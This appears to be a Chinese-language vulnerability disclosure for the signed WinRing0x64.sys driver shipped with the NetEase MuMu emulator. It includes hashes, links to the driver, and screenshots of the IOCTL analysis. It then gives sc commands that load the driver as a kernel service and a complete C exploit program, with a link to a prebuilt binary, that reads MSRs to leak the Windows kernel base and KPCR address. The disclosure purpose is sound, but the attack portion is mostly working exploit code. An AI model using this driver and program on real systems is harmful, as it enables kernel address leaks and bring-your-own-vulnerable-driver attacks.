# mumu驱动漏洞

发现时间2026年12月12日

官网连接https://mumu.163.com/

或者https://a11.gdl.netease.com/MuMuInstaller_3.1.5.0_nochannel-mumu12_zh-Hans_1687258372.exe

这网易的cdn下载站

驱动链接

https://github.com/DDL08/W-P/blob/main/%E7%BD%91%E6%98%93/WinRing0x64.sys

目前是2023年到2026年未曾修改过，都存在驱动文件WinRing0x64.sys

拥有签名

NetEase(Hangzhou) Network Co. Ltd.

Microsoft Windows Hardware Compatibility Publisher

文件hash

MD5    1c57d067b9fc5e9ef9aeb14223481243
SHA1   4ee59164d3259667d3cade58f4c93b4dddf5a92b
SHA256 d5bca2ca464a6cc91344bd85e812a7bac6e7c67038c4929a29e0bc60c7eabe4d
SHA512 a8de7ab7f67cbe2bf25fd772c24344031322dfab77d07fd835109530450683c158f37955982e875a3acbbfaea2e72c0ba5a52d85f3e1e58984ec63c96f6c0ccd



<img width="2560" height="1466" alt="image-20261212151759901" src="https://github.com/user-attachments/assets/c9442bec-dbb8-43b7-b919-e8faef2404c7" />


## 漏洞分析

去看IOCTL

<img width="2201" height="1246" alt="image" src="https://github.com/user-attachments/assets/60552651-8fa0-44d0-852b-1c786d7c15ff" />

<img width="1864" height="1265" alt="image" src="https://github.com/user-attachments/assets/138c7f36-dfd5-4aab-a80f-e0966d1b6fbf" />

<img width="2216" height="1289" alt="image" src="https://github.com/user-attachments/assets/032f673e-7675-4d96-83b6-a4c0858a13f4" />

msr读取源语句

<img width="2382" height="1210" alt="image" src="https://github.com/user-attachments/assets/ede578cd-7888-4e60-adbb-55a19bf41b39" />


## 漏洞复现

<video src="https://github.com/DDL08/W-P/blob/main/%E7%BD%91%E6%98%93/mumu-msr%E5%AF%84%E5%AD%98%E5%99%A8%E8%AF%BB%E5%8F%96.mp4" controls width="100%"></video>

```
sc create WinRing0 type= kernel binPath= "F:\my-claude\msr-tool\WinRing0x64.sys" start= demand

  sc start WinRing0

  sc stop WinRing0
  sc delete WinRing0
```


<img width="2473" height="907" alt="image" src="https://github.com/user-attachments/assets/2490c460-bbbb-47d8-8037-fd0a56993a11" />

## 漏洞利用脚本

编译好的https://github.com/DDL08/W-P/blob/main/%E7%BD%91%E6%98%93/msr.exe



```
// msr.c - 通过 WinRing0 设备读取 MSR (IOCTL 0x9C402084)
// build: cl /nologo /O2 msr.c
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define IOCTL_OLS_READ_MSR      0x9C402084u
#define IOCTL_OLS_GET_VERSION   0x9C402000u
#define IOCTL_OLS_GET_REFCOUNT  0x9C402004u

static const char* DEV_NAME = "\\\\.\\WinRing0_1_2_0";

struct msr_name { unsigned long long idx; const char* name; };
static const struct msr_name WELL_KNOWN[] = {
    { 0x00000010ULL, "IA32_TSC" },
    { 0x0000001BULL, "IA32_APIC_BASE" },
    { 0x0000008BULL, "IA32_BIOS_SIGN_ID" },
    { 0x000000FEULL, "IA32_MTRRCAP" },
    { 0x00000174ULL, "IA32_SYSENTER_CS" },
    { 0x00000175ULL, "IA32_SYSENTER_ESP" },
    { 0x00000176ULL, "IA32_SYSENTER_EIP" },
    { 0x0000017BULL, "IA32_PAT" },
    { 0x000001A0ULL, "IA32_MISC_ENABLE" },
    { 0x000001D9ULL, "IA32_DEBUGCTL" },
    { 0x00000611ULL, "IA32_PMC0" },
    { 0xC0000080ULL, "IA32_EFER" },
    { 0xC0000081ULL, "IA32_STAR" },
    { 0xC0000082ULL, "IA32_LSTAR (nt!KiSystemCall64)" },
    { 0xC0000083ULL, "IA32_CSTAR" },
    { 0xC0000084ULL, "IA32_FMASK" },
    { 0xC0000100ULL, "IA32_FS_BASE" },
    { 0xC0000101ULL, "IA32_GS_BASE (KPCR)" },
    { 0xC0000102ULL, "IA32_KERNEL_GS_BASE" },
    { 0xC0000103ULL, "IA32_TSC_AUX" },
    { 0xC0010010ULL, "SYSCFG (AMD)" },
};

static const char* name_of(unsigned long long idx) {
    for (int i = 0; i < (int)(sizeof(WELL_KNOWN)/sizeof(WELL_KNOWN[0])); i++)
        if (WELL_KNOWN[i].idx == idx) return WELL_KNOWN[i].name;
    return "";
}

static HANDLE open_dev(int* used_access) {
    DWORD masks[] = { GENERIC_READ | GENERIC_WRITE, GENERIC_READ, 0 };
    for (int i = 0; i < 3; i++) {
        HANDLE h = CreateFileA(DEV_NAME, masks[i],
                               FILE_SHARE_READ | FILE_SHARE_WRITE, NULL,
                               OPEN_EXISTING, 0, NULL);
        if (h != INVALID_HANDLE_VALUE) { *used_access = (int)masks[i]; return h; }
    }
    return INVALID_HANDLE_VALUE;
}

static int ioctl(HANDLE h, DWORD code, void* in, DWORD inlen, void* out, DWORD outlen, DWORD* br) {
    return DeviceIoControl(h, code, in, inlen, out, outlen, br, NULL) ? 1 : 0;
}

int main(int argc, char** argv) {
    int acc = 0;
    HANDLE h = open_dev(&acc);
    if (h == INVALID_HANDLE_VALUE) {
        printf("[-] CreateFile(%s) failed: %lu (0x%08lX)\n", DEV_NAME, GetLastError(), GetLastError());
        printf("    hint: 驱动未加载 / 服务未启动 / DACL 不允许当前完整性级别\n");
        return 1;
    }
    printf("[+] opened %s  (access=0x%08X)\n", DEV_NAME, acc);
    DWORD br = 0; DWORD v = 0;
    if (ioctl(h, IOCTL_OLS_GET_VERSION, NULL, 0, &v, sizeof(v), &br)) printf("[+] driver version : 0x%08lX\n", v);
    if (ioctl(h, IOCTL_OLS_GET_REFCOUNT, NULL, 0, &v, sizeof(v), &br)) printf("[+] refcount      : %lu\n", v);
    printf("\n  %-12s %-18s %s\n", "MSR", "VALUE", "NAME");
    printf("  %-12s %-18s %s\n", "------------", "------------------", "----");

    unsigned long long list[64]; int n = 0;
    if (argc > 1) {
        for (int i = 1; i < argc && n < 64; i++)
            list[n++] = strtoull(argv[i], NULL, 0);
    } else {
        for (int i = 0; i < (int)(sizeof(WELL_KNOWN)/sizeof(WELL_KNOWN[0])) && n < 64; i++)
            list[n++] = WELL_KNOWN[i].idx;
    }

    int fails = 0;
    for (int i = 0; i < n; i++) {
        unsigned int idx = (unsigned int)list[i];
        unsigned long long val = 0;
        br = 0;
        if (ioctl(h, IOCTL_OLS_READ_MSR, &idx, sizeof(idx), &val, sizeof(val), &br)) {
            const char* nm = name_of(list[i]);
            printf("  0x%08llX   0x%016llX  %s\n", list[i], val, nm);
            if (list[i] == 0xC0000082ULL)
                printf("  %-12s %-18s nt base ~ 0x%llX\n", "", "", val & ~0xFFFULL);
            if (list[i] == 0xC0000101ULL)
                printf("  %-12s %-18s KPCR 0x%llX (cpu %llu)\n", "", "", val, val & 0xFFF);
        } else {
            DWORD e = GetLastError();
            printf("  0x%08llX    <failed>            err=%lu (0x%08lX)  %s\n", list[i], e, e,
                   (br != 8 && e == 0) ? "short transfer" : "#GP/不存在或被拦截");
            fails++;
        }
    }
    CloseHandle(h);
    return fails ? 2 : 0;
}

```




